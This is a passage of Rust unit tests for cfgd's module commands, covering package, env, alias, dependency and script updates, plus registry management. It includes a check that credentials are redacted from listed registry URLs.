// ─── --package grammar on the module surfaces ─────────────

#[test]
fn cmd_module_update_adds_and_removes_a_sub_list_package_by_its_schema_path() {
    let dir = tempfile::tempdir().unwrap();
    make_module(
        dir.path(),
        "mod1",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: mod1\nspec:\n  packages: []\n",
    );

    let cli = test_cli(dir.path());
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);

    let args = super::ModuleUpdateArgs {
        packages: vec!["brew.casks:firefox".to_string()],
        ..make_module_update_args("mod1")
    };
    cmd_module_update_local(&cli, &printer, &args).unwrap();

    let (doc, _) = load_module_document(dir.path(), "mod1").unwrap();
    assert_eq!(doc.spec.packages[0].name, "firefox");
    assert_eq!(
        doc.spec.packages[0].prefer,
        vec!["brew-cask".to_string()],
        "prefer carries the REGISTERED manager, never the schema path"
    );

    let args = super::ModuleUpdateArgs {
        packages: vec!["-brew.casks:firefox".to_string()],
        ..make_module_update_args("mod1")
    };
    cmd_module_update_local(&cli, &printer, &args).unwrap();
    let (doc, _) = load_module_document(dir.path(), "mod1").unwrap();
    assert!(doc.spec.packages.is_empty(), "firefox must be removed");

    drop(printer);
    let output = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        output.contains("firefox (brew.casks)"),
        "the confirmation must name the schema path, got: {output}"
    );
}

#[test]
fn cmd_module_update_refuses_an_unknown_package_prefix_in_either_direction() {
    let dir = tempfile::tempdir().unwrap();
    make_module(
        dir.path(),
        "mod1",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: mod1\nspec:\n  packages: []\n",
    );

    let cli = test_cli(dir.path());
    let printer = make_printer();

    for token in ["brew.tap:charmbracelet/tap", "-brew.tap:charmbracelet/tap"] {
        let args = super::ModuleUpdateArgs {
            packages: vec![token.to_string()],
            ..make_module_update_args("mod1")
        };
        let err = cmd_module_update_local(&cli, &printer, &args)
            .unwrap_err()
            .to_string();
        assert!(
            err.contains("unknown package manager 'brew.tap'"),
            "'{token}' must be refused, got: {err}"
        );
    }
}

#[test]
fn cmd_module_create_records_a_sub_list_packages_registered_manager() {
    let dir = tempfile::tempdir().unwrap();
    let cli = test_cli(dir.path());
    let printer = make_printer();

    let args = super::ModuleCreateArgs {
        packages: vec!["brew.taps:charmbracelet/tap".to_string()],
        ..make_module_create_args("tapmod")
    };
    crate::cli::RunContext::for_test(&cli, &printer, |run| cmd_module_create(run, &args)).unwrap();

    let (doc, _) = load_module_document(dir.path(), "tapmod").unwrap();
    assert_eq!(doc.spec.packages[0].name, "charmbracelet/tap");
    assert_eq!(
        doc.spec.packages[0].prefer,
        vec!["brew-tap".to_string()],
        "prefer carries the REGISTERED manager, never the schema path"
    );
}

/// A module package entry has no classic slot to carry the distinction, so
/// accepting the token would confirm a schema path the document cannot hold.
#[test]
fn module_surfaces_refuse_a_snap_classic_token() {
    let dir = tempfile::tempdir().unwrap();
    make_module(
        dir.path(),
        "mod1",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: mod1\nspec:\n  packages: []\n",
    );
    let cli = test_cli(dir.path());
    let printer = make_printer();

    let create = super::ModuleCreateArgs {
        packages: vec!["snap.classic:code".to_string()],
        ..make_module_create_args("classicmod")
    };
    let err =
        crate::cli::RunContext::for_test(&cli, &printer, |run| cmd_module_create(run, &create))
            .unwrap_err()
            .to_string();
    assert!(err.contains("use snap:code"), "create: got: {err}");

    for token in ["snap.classic:code", "-snap.classic:code"] {
        let args = super::ModuleUpdateArgs {
            packages: vec![token.to_string()],
            ..make_module_update_args("mod1")
        };
        let err = cmd_module_update_local(&cli, &printer, &args)
            .unwrap_err()
            .to_string();
        assert!(err.contains("use snap:code"), "'{token}': got: {err}");
    }
}

#[test]
fn cmd_module_create_refuses_the_wire_spelling_of_a_virtual_brew_manager() {
    let dir = tempfile::tempdir().unwrap();
    let cli = test_cli(dir.path());
    let printer = make_printer();

    let args = super::ModuleCreateArgs {
        packages: vec!["brew-tap:charmbracelet/tap".to_string()],
        ..make_module_create_args("badmod")
    };
    let err = crate::cli::RunContext::for_test(&cli, &printer, |run| cmd_module_create(run, &args))
        .unwrap_err()
        .to_string();
    assert!(
        err.contains("use brew.taps:charmbracelet/tap"),
        "should name the schema spelling, got: {err}"
    );
}

// ─── cmd_module_update_local — env, aliases, deps, scripts ─

#[test]
fn cmd_module_update_add_env() {
    let dir = tempfile::tempdir().unwrap();
    make_module(
        dir.path(),
        "mod1",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: mod1\nspec:\n  packages: []\n",
    );

    let cli = test_cli(dir.path());
    let printer = make_printer();

    let args = super::ModuleUpdateArgs {
        env: vec!["EDITOR=nvim".to_string()],
        ..make_module_update_args("mod1")
    };
    cmd_module_update_local(&cli, &printer, &args).unwrap();

    let (doc, _) = load_module_document(dir.path(), "mod1").unwrap();
    assert_eq!(doc.spec.env.len(), 1);
    assert_eq!(doc.spec.env[0].name, "EDITOR");
    assert_eq!(doc.spec.env[0].value, "nvim");
}

#[test]
fn cmd_module_update_remove_env() {
    let dir = tempfile::tempdir().unwrap();
    make_module(
        dir.path(),
        "mod1",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: mod1\nspec:\n  env:\n    - name: EDITOR\n      value: vim\n    - name: PAGER\n      value: less\n",
    );

    let cli = test_cli(dir.path());
    let printer = make_printer();

    let args = super::ModuleUpdateArgs {
        env: vec!["-EDITOR".to_string()],
        ..make_module_update_args("mod1")
    };
    cmd_module_update_local(&cli, &printer, &args).unwrap();

    let (doc, _) = load_module_document(dir.path(), "mod1").unwrap();
    assert_eq!(doc.spec.env.len(), 1);
    assert_eq!(doc.spec.env[0].name, "PAGER");
}

#[test]
fn cmd_module_update_add_alias() {
    let dir = tempfile::tempdir().unwrap();
    make_module(
        dir.path(),
        "mod1",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: mod1\nspec:\n  packages: []\n",
    );

    let cli = test_cli(dir.path());
    let printer = make_printer();

    let args = super::ModuleUpdateArgs {
        aliases: vec!["ll=ls -la".to_string()],
        ..make_module_update_args("mod1")
    };
    cmd_module_update_local(&cli, &printer, &args).unwrap();

    let (doc, _) = load_module_document(dir.path(), "mod1").unwrap();
    assert_eq!(doc.spec.aliases.len(), 1);
    assert_eq!(doc.spec.aliases[0].name, "ll");
    assert_eq!(doc.spec.aliases[0].command, "ls -la");
}

#[test]
fn cmd_module_update_remove_alias() {
    let dir = tempfile::tempdir().unwrap();
    make_module(
        dir.path(),
        "mod1",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: mod1\nspec:\n  aliases:\n    - name: ll\n      command: ls -la\n    - name: gs\n      command: git status\n",
    );

    let cli = test_cli(dir.path());
    let printer = make_printer();

    let args = super::ModuleUpdateArgs {
        aliases: vec!["-ll".to_string()],
        ..make_module_update_args("mod1")
    };
    cmd_module_update_local(&cli, &printer, &args).unwrap();

    let (doc, _) = load_module_document(dir.path(), "mod1").unwrap();
    assert_eq!(doc.spec.aliases.len(), 1);
    assert_eq!(doc.spec.aliases[0].name, "gs");
}

#[test]
fn cmd_module_update_add_depends() {
    let dir = tempfile::tempdir().unwrap();
    make_module(
        dir.path(),
        "mod1",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: mod1\nspec:\n  packages: []\n",
    );

    let cli = test_cli(dir.path());
    let printer = make_printer();

    let args = super::ModuleUpdateArgs {
        depends: vec!["base".to_string(), "core".to_string()],
        ..make_module_update_args("mod1")
    };
    cmd_module_update_local(&cli, &printer, &args).unwrap();

    let (doc, _) = load_module_document(dir.path(), "mod1").unwrap();
    assert_eq!(doc.spec.depends, vec!["base", "core"]);
}

#[test]
fn cmd_module_update_remove_depends() {
    let dir = tempfile::tempdir().unwrap();
    make_module(
        dir.path(),
        "mod1",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: mod1\nspec:\n  depends:\n    - base\n    - core\n",
    );

    let cli = test_cli(dir.path());
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);

    let args = super::ModuleUpdateArgs {
        depends: vec!["-base".to_string()],
        ..make_module_update_args("mod1")
    };
    cmd_module_update_local(&cli, &printer, &args).unwrap();

    let (doc, _) = load_module_document(dir.path(), "mod1").unwrap();
    assert_eq!(doc.spec.depends, vec!["core"]);

    let output = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        output.contains("Removed dependency: base"),
        "should confirm removal, got: {output}"
    );
}

#[test]
fn cmd_module_update_add_post_apply_script() {
    let dir = tempfile::tempdir().unwrap();
    make_module(
        dir.path(),
        "mod1",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: mod1\nspec:\n  packages: []\n",
    );

    let cli = test_cli(dir.path());
    let printer = make_printer();

    let args = super::ModuleUpdateArgs {
        post_apply: vec!["echo hello".to_string()],
        ..make_module_update_args("mod1")
    };
    cmd_module_update_local(&cli, &printer, &args).unwrap();

    let (doc, _) = load_module_document(dir.path(), "mod1").unwrap();
    let scripts = doc.spec.scripts.unwrap();
    assert_eq!(scripts.post_apply.len(), 1);
    assert_eq!(scripts.post_apply[0].run_str(), "echo hello");
}

#[test]
fn cmd_module_update_remove_post_apply_script() {
    let dir = tempfile::tempdir().unwrap();
    make_module(
        dir.path(),
        "mod1",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: mod1\nspec:\n  scripts:\n    postApply:\n      - echo hello\n      - echo bye\n",
    );

    let cli = test_cli(dir.path());
    let printer = make_printer();

    let args = super::ModuleUpdateArgs {
        post_apply: vec!["-echo hello".to_string()],
        ..make_module_update_args("mod1")
    };
    cmd_module_update_local(&cli, &printer, &args).unwrap();

    let (doc, _) = load_module_document(dir.path(), "mod1").unwrap();
    let scripts = doc.spec.scripts.unwrap();
    assert_eq!(scripts.post_apply.len(), 1);
    assert_eq!(scripts.post_apply[0].run_str(), "echo bye");
}

#[test]
fn cmd_module_update_description() {
    let dir = tempfile::tempdir().unwrap();
    make_module(
        dir.path(),
        "mod1",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: mod1\nspec:\n  packages: []\n",
    );

    let cli = test_cli(dir.path());
    let printer = make_printer();

    let args = super::ModuleUpdateArgs {
        description: Some("Updated description".to_string()),
        ..make_module_update_args("mod1")
    };
    cmd_module_update_local(&cli, &printer, &args).unwrap();

    let (doc, _) = load_module_document(dir.path(), "mod1").unwrap();
    assert_eq!(
        doc.metadata.description,
        Some("Updated description".to_string())
    );
}

#[test]
fn cmd_module_update_no_changes_reports() {
    let dir = tempfile::tempdir().unwrap();
    make_module(
        dir.path(),
        "mod1",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: mod1\nspec:\n  packages: []\n",
    );

    let cli = test_cli(dir.path());
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);

    let args = make_module_update_args("mod1");
    cmd_module_update_local(&cli, &printer, &args).unwrap();

    let output = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        output.contains("No changes specified"),
        "should report no changes, got: {output}"
    );
}

#[test]
fn cmd_module_update_nonexistent_fails() {
    let dir = tempfile::tempdir().unwrap();
    std::fs::create_dir_all(dir.path().join("modules")).unwrap();

    let cli = test_cli(dir.path());
    let printer = make_printer();

    let args = make_module_update_args("ghost");
    let err = cmd_module_update_local(&cli, &printer, &args).unwrap_err();
    assert!(
        err.to_string().contains("not found"),
        "should report not found, got: {err}"
    );
}

#[test]
fn cmd_module_update_json_absent_reports_not_found() {
    let dir = tempfile::tempdir().unwrap();
    std::fs::create_dir_all(dir.path().join("modules")).unwrap();

    let cli = test_cli_json(dir.path());
    let (printer, _cap) = cfgd_core::output::Printer::for_test_doc();

    let args = make_module_update_args("ghost");
    let err = cmd_module_update_local(&cli, &printer, &args).unwrap_err();
    drop(printer);

    let meta = err
        .downcast_ref::<crate::cli::CliErrorMeta>()
        .expect("handler returns CliErrorMeta");
    assert_eq!(
        meta.error_kind, "not_found",
        "an absent module is genuinely not-found, got: {}",
        meta.error_kind
    );
}

#[test]
fn cmd_module_update_json_malformed_reports_parse_failed() {
    let dir = tempfile::tempdir().unwrap();
    // module.yaml exists but has a duplicate key — a parse error, NOT not-found.
    make_module(
        dir.path(),
        "broken",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: broken\n  name: broken\nspec:\n  packages: []\n",
    );

    let cli = test_cli_json(dir.path());
    let (printer, _cap) = cfgd_core::output::Printer::for_test_doc();

    let args = super::ModuleUpdateArgs {
        packages: vec!["ripgrep".to_string()],
        ..make_module_update_args("broken")
    };
    let err = cmd_module_update_local(&cli, &printer, &args).unwrap_err();
    drop(printer);

    let meta = err
        .downcast_ref::<crate::cli::CliErrorMeta>()
        .expect("handler returns CliErrorMeta");
    assert_eq!(
        meta.error_kind, "parse_failed",
        "a present-but-malformed module.yaml is a parse failure, got: {}",
        meta.error_kind
    );
    // Exit-code survival: the inner typed CfgdError must remain downcastable
    // through the context wrap so main.rs resolves the parse exit code (4).
    assert!(
        err.downcast_ref::<cfgd_core::errors::CfgdError>().is_some(),
        "inner CfgdError must survive the cli_error_ctx wrap"
    );
}

#[test]
fn cmd_module_update_add_files_with_duplicate_basename_bails() {
    let dir = tempfile::tempdir().unwrap();
    make_module(
        dir.path(),
        "mod1",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: mod1\nspec:\n  packages: []\n",
    );
    // Two distinct source files, same basename — must be rejected so
    // they don't silently overwrite each other in the module's files/ dir.
    let src_dir = tempfile::tempdir().unwrap();
    let a = src_dir.path().join("a");
    let b = src_dir.path().join("b");
    std::fs::create_dir_all(&a).unwrap();
    std::fs::create_dir_all(&b).unwrap();
    let f1 = a.join("conflict.toml");
    let f2 = b.join("conflict.toml");
    std::fs::write(&f1, b"first").unwrap();
    std::fs::write(&f2, b"second").unwrap();

    let cli = test_cli(dir.path());
    let printer = make_printer();
    let args = super::ModuleUpdateArgs {
        files: vec![f1.display().to_string(), f2.display().to_string()],
        ..make_module_update_args("mod1")
    };
    let err = cmd_module_update_local(&cli, &printer, &args).unwrap_err();
    let msg = err.to_string();
    assert!(
        msg.contains("Duplicate file basename") && msg.contains("conflict.toml"),
        "must bail with the offending basename so the user fixes the conflict: {msg}"
    );
}

// ─── cmd_module_create — non-interactive flags ─────────────

#[test]
fn cmd_module_create_with_env_and_aliases() {
    let dir = setup_config_dir();
    let cli = test_cli(dir.path());
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);

    let args = super::ModuleCreateArgs {
        description: Some("Test module".to_string()),
        env: vec!["EDITOR=nvim".to_string()],
        aliases: vec!["ll=ls -la".to_string()],
        ..make_module_create_args("env-mod")
    };
    crate::cli::RunContext::for_test(&cli, &printer, |run| cmd_module_create(run, &args)).unwrap();
    drop(printer);

    let module_yaml = dir
        .path()
        .join("modules")
        .join("env-mod")
        .join("module.yaml");
    let raw = std::fs::read_to_string(&module_yaml).unwrap();
    assert_eq!(
        raw.lines().next().unwrap(),
        cfgd_core::config::schema_modeline(
            cfgd_core::config::SchemaDocKind::Module,
            env!("CARGO_PKG_VERSION")
        )
        .trim_end(),
        "scaffolded module.yaml must start with the schema modeline"
    );

    // load_module_document parsing doubles as the modeline round-trip proof.
    let (doc, _) = load_module_document(dir.path(), "env-mod").unwrap();
    assert_eq!(doc.spec.env.len(), 1);
    assert_eq!(doc.spec.env[0].name, "EDITOR");
    assert_eq!(doc.spec.aliases.len(), 1);
    assert_eq!(doc.spec.aliases[0].name, "ll");

    let output = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        output.contains("Created at"),
        "should confirm creation, got: {output}"
    );
}

#[test]
fn cmd_module_create_with_depends_and_scripts() {
    let dir = setup_config_dir();
    let cli = test_cli(dir.path());
    let printer = make_printer();

    let args = super::ModuleCreateArgs {
        depends: vec!["base".to_string()],
        post_apply: vec!["echo setup".to_string()],
        ..make_module_create_args("dep-mod")
    };
    crate::cli::RunContext::for_test(&cli, &printer, |run| cmd_module_create(run, &args)).unwrap();

    let (doc, _) = load_module_document(dir.path(), "dep-mod").unwrap();
    assert_eq!(doc.spec.depends, vec!["base"]);
    assert!(doc.spec.scripts.is_some());
    let scripts = doc.spec.scripts.unwrap();
    assert_eq!(scripts.post_apply.len(), 1);
}

#[test]
fn cmd_module_create_invalid_name_fails() {
    let dir = setup_config_dir();
    let cli = test_cli(dir.path());
    let printer = make_printer();

    let args = make_module_create_args(".bad-name");
    let err = crate::cli::RunContext::for_test(&cli, &printer, |run| cmd_module_create(run, &args))
        .unwrap_err();
    assert!(
        err.to_string().contains("cannot start with"),
        "should reject invalid name, got: {err}"
    );
}

// ─── cmd_module_delete — edge cases ────────────────────────

#[test]
fn cmd_module_delete_nonexistent_fails() {
    let dir = setup_config_dir();
    let cli = test_cli(dir.path());
    let printer = make_printer();

    let err = crate::cli::RunContext::for_test(&cli, &printer, |run| {
        cmd_module_delete(run, "ghost", true, false, false)
    })
    .unwrap_err();
    assert!(
        err.to_string().contains("not found"),
        "should report not found, got: {err}"
    );
}

#[test]
fn cmd_module_delete_invalid_name_fails() {
    let dir = setup_config_dir();
    let cli = test_cli(dir.path());
    let printer = make_printer();

    let err = crate::cli::RunContext::for_test(&cli, &printer, |run| {
        cmd_module_delete(run, "-bad", true, false, false)
    })
    .unwrap_err();
    assert!(
        err.to_string().contains("cannot start with"),
        "should reject invalid name, got: {err}"
    );
}

// ─── cmd_module_registry_add ────────────────────────────────

#[test]
fn cmd_module_registry_add_creates_entry() {
    let dir = setup_config_dir();
    let cli = test_cli(dir.path());
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);

    cmd_module_registry_add(
        &cli,
        &printer,
        "https://github.com/team/modules.git",
        Some("team"),
    )
    .unwrap();
    drop(printer);

    let output = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        output.contains("Added module registry 'team'"),
        "should confirm add, got: {output}"
    );

    // Verify config was updated
    let contents = std::fs::read_to_string(dir.path().join("cfgd.yaml")).unwrap();
    assert!(
        contents.contains("team"),
        "config should contain registry name, got: {contents}"
    );
}

#[test]
fn cmd_module_registry_add_expands_github_shorthand() {
    let dir = setup_config_dir();
    let cli = test_cli(dir.path());
    let printer = make_printer();

    // No --name: the name must be derived from the EXPANDED URL, which is only
    // possible if the shorthand became a github.com URL before extraction.
    cmd_module_registry_add(&cli, &printer, "cfgd-community/modules", None).unwrap();

    let contents = std::fs::read_to_string(dir.path().join("cfgd.yaml")).unwrap();
    assert!(
        contents.contains("https://github.com/cfgd-community/modules.git"),
        "shorthand must be persisted as a full clone URL, got: {contents}"
    );
    assert!(
        contents.contains("cfgd-community"),
        "registry name must be derived from the expanded URL, got: {contents}"
    );
}

#[test]
fn cmd_module_registry_add_leaves_non_github_url_untouched() {
    let dir = setup_config_dir();
    let cli = test_cli(dir.path());
    let printer = make_printer();

    cmd_module_registry_add(
        &cli,
        &printer,
        "https://gitlab.example.com/acme/modules.git",
        Some("acme"),
    )
    .unwrap();

    let contents = std::fs::read_to_string(dir.path().join("cfgd.yaml")).unwrap();
    assert!(
        contents.contains("https://gitlab.example.com/acme/modules.git"),
        "a self-hosted URL must be persisted verbatim, got: {contents}"
    );
    assert!(
        !contents.contains("github.com"),
        "a self-hosted URL must never be redirected to github.com, got: {contents}"
    );
}

#[test]
fn cmd_module_registry_add_duplicate_is_noop() {
    let dir = setup_config_dir();
    let cli = test_cli(dir.path());
    let printer1 = make_printer();

    cmd_module_registry_add(
        &cli,
        &printer1,
        "https://github.com/team/modules.git",
        Some("team"),
    )
    .unwrap();

    // Second add should be a no-op
    let (printer2, buf2) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);
    cmd_module_registry_add(
        &cli,
        &printer2,
        "https://github.com/team/other.git",
        Some("team"),
    )
    .unwrap();
    drop(printer2);

    let output = cfgd_core::test_helpers::captured_text(&buf2);
    assert!(
        output.contains("already configured"),
        "should report already configured, got: {output}"
    );
}

#[test]
fn cmd_module_registry_add_no_config_fails() {
    let dir = tempfile::tempdir().unwrap();
    let cli = test_cli(dir.path());
    let printer = make_printer();

    let err = cmd_module_registry_add(&cli, &printer, "https://example.com/reg.git", Some("test"))
        .unwrap_err();
    assert!(
        err.to_string().contains("cfgd.yaml"),
        "should fail without config, got: {err}"
    );
}

// ─── cmd_module_registry_remove ─────────────────────────────

#[test]
fn cmd_module_registry_remove_existing() {
    let dir = setup_config_dir();
    let cli = test_cli(dir.path());
    let printer1 = make_printer();

    // Add first
    cmd_module_registry_add(
        &cli,
        &printer1,
        "https://example.com/reg.git",
        Some("myrepo"),
    )
    .unwrap();

    // Remove
    let (printer2, buf2) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);
    cmd_module_registry_remove(&cli, &printer2, "myrepo", false).unwrap();
    drop(printer2);

    let output = cfgd_core::test_helpers::captured_text(&buf2);
    assert!(
        output.contains("Removed module registry 'myrepo'"),
        "should confirm removal, got: {output}"
    );
}

#[test]
fn cmd_module_registry_remove_not_found() {
    // Removing an absent registry is now a strict not-found error (exit 6),
    // uniform with every other named-resource miss — not an idempotent no-op.
    let dir = setup_config_dir();
    let cli = test_cli(dir.path());
    let (printer, _buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);

    let err = cmd_module_registry_remove(&cli, &printer, "nonexistent", false).unwrap_err();
    drop(printer);

    let meta = err
        .downcast_ref::<crate::cli::CliErrorMeta>()
        .expect("handler returns CliErrorMeta");
    assert_eq!(meta.error_kind, "registry_not_found");
    assert_eq!(
        crate::cli::exit_code_for_anyhow(&err),
        cfgd_core::exit::ExitCode::NotFound,
    );
}

// ─── cmd_module_registry_rename ─────────────────────────────

#[test]
fn cmd_module_registry_rename_success() {
    let dir = setup_config_dir();
    let cli = test_cli(dir.path());
    let printer1 = make_printer();

    cmd_module_registry_add(
        &cli,
        &printer1,
        "https://example.com/reg.git",
        Some("old-name"),
    )
    .unwrap();

    let (printer2, buf2) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);
    crate::cli::RunContext::for_test(&cli, &printer2, |run| {
        cmd_module_registry_rename(run, "old-name", "new-name")
    })
    .unwrap();
    drop(printer2);

    let output = cfgd_core::test_helpers::captured_text(&buf2);
    assert!(
        output.contains("Renamed registry 'old-name' to 'new-name'"),
        "should confirm rename, got: {output}"
    );

    // Verify config
    let contents = std::fs::read_to_string(dir.path().join("cfgd.yaml")).unwrap();
    assert!(contents.contains("new-name"));
    assert!(!contents.contains("old-name"));
}

#[test]
fn cmd_module_registry_rename_not_found_fails() {
    let dir = setup_config_dir();
    let cli = test_cli(dir.path());
    let printer = make_printer();

    let err = crate::cli::RunContext::for_test(&cli, &printer, |run| {
        cmd_module_registry_rename(run, "ghost", "new")
    })
    .unwrap_err();
    assert!(
        err.to_string().contains("not found"),
        "should report not found, got: {err}"
    );
}

#[test]
fn cmd_module_registry_rename_target_exists_fails() {
    let dir = setup_config_dir();
    let cli = test_cli(dir.path());
    let printer1 = make_printer();

    cmd_module_registry_add(&cli, &printer1, "https://example.com/a.git", Some("alpha")).unwrap();
    cmd_module_registry_add(&cli, &printer1, "https://example.com/b.git", Some("beta")).unwrap();

    let printer2 = make_printer();
    let err = crate::cli::RunContext::for_test(&cli, &printer2, |run| {
        cmd_module_registry_rename(run, "alpha", "beta")
    })
    .unwrap_err();
    assert!(
        err.to_string().contains("already exists"),
        "should report already exists, got: {err}"
    );
}

// ─── cmd_module_registry_list ───────────────────────────────

#[test]
fn cmd_module_registry_list_empty() {
    let dir = setup_config_dir();
    let cli = test_cli(dir.path());
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);

    crate::cli::RunContext::for_test(&cli, &printer, cmd_module_registry_list).unwrap();
    drop(printer);

    let output = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        output.contains("No module registries"),
        "should report no registries, got: {output}"
    );
}

#[test]
fn cmd_module_registry_list_with_entries() {
    let dir = setup_config_dir();
    let cli = test_cli(dir.path());
    let printer1 = make_printer();

    cmd_module_registry_add(&cli, &printer1, "https://example.com/a.git", Some("alpha")).unwrap();
    cmd_module_registry_add(&cli, &printer1, "https://example.com/b.git", Some("beta")).unwrap();

    let (printer2, buf2) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);
    crate::cli::RunContext::for_test(&cli, &printer2, cmd_module_registry_list).unwrap();
    drop(printer2);

    let output = cfgd_core::test_helpers::captured_text(&buf2);
    assert!(output.contains("alpha"), "should list alpha, got: {output}");
    assert!(output.contains("beta"), "should list beta, got: {output}");
}

#[test]
fn cmd_module_registry_list_json() {
    let dir = setup_config_dir();
    let cli = test_cli(dir.path());
    let printer1 = make_printer();

    cmd_module_registry_add(&cli, &printer1, "https://example.com/r.git", Some("team")).unwrap();

    let cli_json = test_cli_json(dir.path());
    let (printer2, cap) = cfgd_core::output::Printer::for_test_doc();
    crate::cli::RunContext::for_test(&cli_json, &printer2, cmd_module_registry_list).unwrap();
    drop(printer2);

    let json = cap.json().expect("doc captured json");
    assert!(json.is_array());
    let arr = json.as_array().unwrap();
    assert_eq!(arr.len(), 1);
    assert_eq!(arr[0]["name"], "team");
    assert!(arr[0]["url"].as_str().unwrap().contains("example.com"));
}

/// The table and the `-o json` payload both drop the credentials a declared
/// registry URL carries, and the document keeps them for the fetch.
#[test]
fn a_credentialed_registry_url_is_listed_without_its_credentials() {
    const DECLARED: &str = "https://tj:ghp_s3cr3t@example.com/team.git";
    let dir = setup_config_dir();
    let cli = test_cli(dir.path());
    cmd_module_registry_add(&cli, &make_printer(), DECLARED, Some("team")).unwrap();

    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);
    crate::cli::RunContext::for_test(&cli, &printer, cmd_module_registry_list).unwrap();
    drop(printer);
    let human = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        human.contains("https://example.com/team.git"),
        "the table renders the URL without its userinfo: {human}"
    );
    assert!(
        !human.contains("ghp_s3cr3t") && !human.contains("tj:"),
        "no credential reaches the terminal: {human}"
    );

    let cli_json = test_cli_json(dir.path());
    let (printer, cap) = cfgd_core::output::Printer::for_test_doc();
    crate::cli::RunContext::for_test(&cli_json, &printer, cmd_module_registry_list).unwrap();
    drop(printer);
    let json = cap.json().expect("doc captured json");
    assert_eq!(
        json.as_array().and_then(|a| a.first()).map(|e| &e["url"]),
        Some(&serde_json::json!("https://example.com/team.git")),
        "the payload carries the URL without its userinfo: {json}"
    );
    let stored = std::fs::read_to_string(dir.path().join("cfgd.yaml")).unwrap();
    assert!(
        stored.contains(DECLARED),
        "the stored URL stays whole: {stored}"
    );
}

#[test]
fn cmd_module_registry_list_no_config() {
    let dir = tempfile::tempdir().unwrap();
    let cli = test_cli(dir.path());
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);

    crate::cli::RunContext::for_test(&cli, &printer, cmd_module_registry_list).unwrap();
    drop(printer);

    let output = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        output.contains("No config found"),
        "should report no config, got: {output}"
    );
}

// ─── cmd_module_keys_list ───────────────────────────────────

#[test]
fn cmd_module_keys_list_no_keys() {
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);
    cmd_module_keys_list(&printer, None).unwrap();
    drop(printer);

    let output = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        output.contains("No signing keys found"),
        "should report no keys, got: {output}"
    );
}

// ─── cmd_module_search — no registries ──────────────────────

#[test]
fn cmd_module_search_no_config_fails() {
    let dir = tempfile::tempdir().unwrap();
    let cli = test_cli(dir.path());
    let printer = make_printer();

    let err =
        crate::cli::RunContext::for_test(&cli, &printer, |run| cmd_module_search(run, "test"))
            .unwrap_err();
    assert!(
        err.to_string().contains("config"),
        "should fail without config, got: {err}"
    );
}

#[test]
fn cmd_module_search_no_registries() {
    let dir = setup_config_dir();
    let cli = test_cli(dir.path());
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);

    crate::cli::RunContext::for_test(&cli, &printer, |run| cmd_module_search(run, "test")).unwrap();
    drop(printer);

    let output = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        output.contains("No module registries"),
        "should report no registries, got: {output}"
    );
}

#[test]
fn cmd_module_search_no_registries_json() {
    let dir = setup_config_dir();
    let cli = test_cli_json(dir.path());
    let (printer, cap) = cfgd_core::output::Printer::for_test_doc();

    crate::cli::RunContext::for_test(&cli, &printer, |run| cmd_module_search(run, "test")).unwrap();
    drop(printer);

    let json = cap.json().expect("doc captured json");
    assert!(json.is_array());
    assert_eq!(json.as_array().unwrap().len(), 0);
}

// ─── cmd_module_keys_generate — no cosign ───────────────────

#[test]
#[serial_test::serial]
fn cmd_module_keys_generate_no_cosign_fails() {
    // Parallel CosignTestShim tests set CFGD_COSIGN_BIN; force provision_cosign
    // through the PATH-only branch, and empty PATH so the missing-tool error
    // fires whether or not the host has cosign. Spawn-exclusion guard first
    // so it drops last, bracketing the empty-PATH window.
    let _spawn_excl = cfgd_core::test_helpers::path_env_mutation_guard();
    // The memos outlive the empty-PATH window they were filled outside of, so
    // a sibling's probe would answer "brew is available" here and cfgd would
    // spawn it.
